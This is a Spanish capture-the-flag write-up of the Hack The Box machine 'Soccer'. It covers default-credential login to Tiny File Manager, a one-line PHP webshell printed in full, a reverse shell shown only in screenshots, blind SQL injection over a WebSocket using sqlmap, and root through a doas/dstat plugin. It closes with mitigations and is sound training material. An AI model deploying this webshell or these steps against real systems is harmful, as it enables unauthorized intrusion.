---
titulo: "Soccer"
fecha: 2026-12-21
plataforma: htb
so: linux
dificultad: Fácil
estado: publicado
tecnicas: [enumeracion-web, fuzzing, credenciales-por-defecto, carga-de-archivos, webshell, rce, fuzzing-vhost, inyeccion-sql, reutilizacion-de-credenciales, gtfobins]
herramientas: [nmap, feroxbuster, ffuf, burpsuite, sqlmap, nc]
htb: "https://app.hackthebox.com/machines/Soccer"
---

# Soccer

[![Icono de la máquina Soccer en Hack The Box](capturas/soccer-icono.png){ .maquina-icono }](https://app.hackthebox.com/machines/Soccer)

## Resumen

Máquina **Linux** con tres capas. La web principal (`soccer.htb`) esconde un **Tiny File Manager**
en `/tiny` accesible con **credenciales por defecto**; desde ahí se sube una **webshell PHP** a una
carpeta con permisos de escritura y se obtiene ejecución de comandos como `www-data`, que se convierte
en una **reverse shell**.

Ya dentro, la configuración de **nginx** revela un *virtual host*, `soc-player.soccer.htb`, una app en
**Node/Express** que valida entradas (*tickets*) a través de un **WebSocket** en el puerto 9091. Ese
parámetro es vulnerable a una **inyección SQL ciega basada en booleanos**; con **sqlmap** apuntando al
WebSocket se extrae la base de datos `soccer_db` y las credenciales del usuario **player**, que sirven
para entrar por **SSH**.

Para root, `player` tiene el binario **`doas`** (SUID) configurado para ejecutar **`dstat`** como root.
`dstat` carga *plugins* de Python de un directorio escribible: se coloca un *plugin* malicioso y se
ejecuta con `doas dstat --pwn`, lo que da una shell de **root** (técnica de **GTFOBins**).

## Reconocimiento

El TTL cercano a **63** indica **Linux**:

![Ping y TTL 63](capturas/soccer-01-ping.png)

El escaneo de versiones deja **SSH (22, OpenSSH 8.2p1)**, **HTTP (80, nginx 1.18.0)** que redirige a
`soccer.htb`, y un puerto **9091** que nmap no identifica (más adelante resulta ser un WebSocket). Se
añade `soccer.htb` al `/etc/hosts`:

![Puertos abiertos](capturas/soccer-02-puertos.png)

La web es la landing estática de un club de fútbol ("HTB FootBall Club"):

![Web principal soccer.htb](capturas/soccer-03-web.png)

Se confirma el servidor **nginx 1.18.0 (Ubuntu)**:

![Versión de nginx](capturas/soccer-04-nginx-version.png)

## Enumeración

La web estática no aporta nada, así que se fuzzea en busca de rutas. Aparece **`/tiny`** y, dentro,
**`/tiny/uploads`**:

![Fuzzing de rutas con feroxbuster](capturas/soccer-05-feroxbuster.png)

`/tiny` es un **Tiny File Manager** (gestor de ficheros en PHP):

![Login de Tiny File Manager](capturas/soccer-06-tiny-login.png)

Con las **credenciales por defecto** del software (`user` / `12345`) se entra:

![Sesión iniciada en Tiny File Manager](capturas/soccer-07-tiny-logueado.png)

## Acceso inicial — webshell PHP

La carpeta `tiny/uploads` permite **subir ficheros** y la web corre sobre **PHP**. La subida de una
*reverse shell* no funciona, pero sí una **webshell** sencilla (ejecución de comandos vía parámetro
`cmd`), cogida de un repositorio público:

```php
<?php if(isset($_GET['cmd'])) { system($_GET['cmd'] . ' 2>&1'); } ?>
```

![Webshell subida a tiny/uploads](capturas/soccer-09-webshell-subida.png)

Al abrirla con `?cmd=whoami` responde **`www-data`**: hay RCE:

![Ejecución de comandos: www-data](capturas/soccer-10-webshell-whoami.png)

Para la shell interactiva se usa un *payload* `bash` **codificado en base64** (para que la web no
rompa el payload al pasarlo por la URL):

![Reverse shell en base64](capturas/soccer-11-revshell-base64.png)

Con un `nc` a la escucha se recibe la shell como `www-data`:

![Reverse shell recibida](capturas/soccer-12-revshell.png)

## Pivote al segundo sitio — `soc-player.soccer.htb`

Tras un buen rato de enumeración, lo útil aparece en la configuración de **nginx**: un *virtual host*
**`soc-player.soccer.htb`** que hace de *proxy* a una app en `localhost:3000`:

![Virtual host en la configuración de nginx](capturas/soccer-13-nginx-vhost.png)

Añadido al `/etc/hosts`, el nuevo sitio sí tiene funcionalidad (Login, Match, Signup):

![Sitio soc-player.soccer.htb](capturas/soccer-14-socplayer-web.png)

Se fuzzea el nuevo *host* (aparecen `/login`, `/signup`, `/check`…):

![Fuzzing de soc-player](capturas/soccer-15-ffuf-socplayer.png)

Se crea una cuenta:

![Registro de cuenta](capturas/soccer-16-signup.png)

La ruta `/check` comprueba un **número de ticket**:

![Comprobador de tickets](capturas/soccer-17-check-ticket.png)

Lo único con pinta de vulnerable es ese *ticket* y el formulario de login, así que se leen ambas
peticiones con **Burp**. El login responde de un backend **Express** (Node):

![Login en Burp: backend Express](capturas/soccer-18-login-burp.png)

## Inyección SQL ciega sobre WebSocket

El JavaScript del sitio revela que `/check` no manda el ticket por HTTP, sino por un **WebSocket** a
`ws://soc-player.soccer.htb:9091` (el puerto 9091 del principio):

![El ticket viaja por WebSocket](capturas/soccer-19-websocket-js.png)

Probando el parámetro `id` sobre el WebSocket se ve el comportamiento de una **inyección SQL ciega
basada en booleanos**: una condición **falsa** dice *"Ticket Doesn't Exist"*…

![Condición falsa: el ticket no existe](capturas/soccer-20-sqli-falso.png)

…y una condición **verdadera** dice *"Ticket Exists"*:

![Condición verdadera: el ticket existe](capturas/soccer-21-sqli-verdadero.png)

Para automatizarlo se usa **Burp** para manejar el WebSocket y **sqlmap** apuntando contra esa
entrada:

![WebSocket en el Repeater de Burp](capturas/soccer-22-websocket-burp.png)

sqlmap confirma **MySQL ≥ 8.0.0** y la base de datos **`soccer_db`**:

![sqlmap: bases de datos](capturas/soccer-23-sqlmap-dbs.png)

De la tabla `accounts` salen las credenciales del usuario **player**:

![Credenciales de player extraídas](capturas/soccer-24-sqlmap-creds.png)

## Flag de usuario — SSH como `player`

Esas credenciales sirven para entrar por **SSH** y leer la flag de usuario:

![SSH como player y flag de usuario](capturas/soccer-25-ssh-user-flag.png)

## Escalada de privilegios — `doas` + `dstat` (GTFOBins)

Buscando binarios **SUID** aparece uno poco habitual, **`/usr/local/bin/doas`** (el equivalente a
`sudo` de OpenBSD):

![Binario SUID doas](capturas/soccer-26-suid-doas.png)

Ejecutar `doas` directamente para una shell de root no es el camino; la pista está en su configuración.
`/usr/local/etc/doas.conf` permite a `player` ejecutar **`/usr/bin/dstat`** como root sin contraseña:

![doas.conf: player puede ejecutar dstat como root](capturas/soccer-27-doas-conf.png)

**`dstat`** carga *plugins* de Python desde varios directorios, entre ellos uno **escribible**
(`/usr/local/share/dstat/`). Es una técnica conocida de **GTFOBins**: se crea un *plugin*
`dstat_pwn.py` que lanza una shell…

![Directorio de plugins de dstat](capturas/soccer-28-dstat-plugins.png)

…y se invoca con `doas /usr/bin/dstat --pwn`, obteniendo shell de **root**:

![doas dstat --pwn → root](capturas/soccer-29-root.png)

![Flag de root](capturas/soccer-30-root-flag.png)

![Máquina Soccer resuelta](capturas/soccer-31-solved.png)

## Mitigación

- **Credenciales por defecto (Tiny File Manager):** cambiar las contraseñas por defecto (`user:12345`,
  `admin:admin@123`) y, mejor aún, no exponer un gestor de ficheros en Internet. Restringir por IP o
  autenticación fuerte.
- **Subida de ficheros sin restricción:** la carpeta `uploads` permitía ejecutar PHP. No servir como
  ejecutable lo que el usuario sube; guardar las subidas fuera del *document root* y validar tipo y
  contenido.
- **Inyección SQL (WebSocket):** usar **consultas parametrizadas**; el que viaje por WebSocket no la
  hace menos peligrosa. Validar y tipar el `id` del ticket.
- **`doas` + `dstat`:** no permitir ejecutar como root binarios que **cargan código** de rutas
  escribibles. Si hace falta, fijar un `PYTHONPATH`/directorio de *plugins* no escribible por el
  usuario y revisar GTFOBins antes de dar un binario por `doas`/`sudo`.

## Lo que me costó / Lo que aprendí

De Soccer me llevo dos cosas. La primera, que una caja puede tener **varias webs encadenadas**: lo
cómodo era quedarse en `soccer.htb`, pero la clave estaba en leer la **config de nginx** desde dentro y
descubrir `soc-player.soccer.htb`. La segunda, y la que más me costó, fue entender que el `/check` **no
mandaba el ticket por HTTP normal** sino por un **WebSocket** —de ahí el puerto 9091 que nmap no sabía
identificar—. Hasta que no vi el JavaScript no até cabos.

La inyección SQL ciega por WebSocket fue un dolor de cabeza: confirmar la condición verdadera/falsa a
mano (`and 1=1` vs `and 1=2`) y luego montar que **sqlmap** hablara con el WebSocket a través de Burp.
Y el final con **`doas` + `dstat`** me enseñó a no obsesionarme con sacar una shell directa: muchas
veces el binario privilegiado no te da root por sí solo, sino **porque carga código tuyo** (el *plugin*
de `dstat`), que es justo lo que documenta GTFOBins.
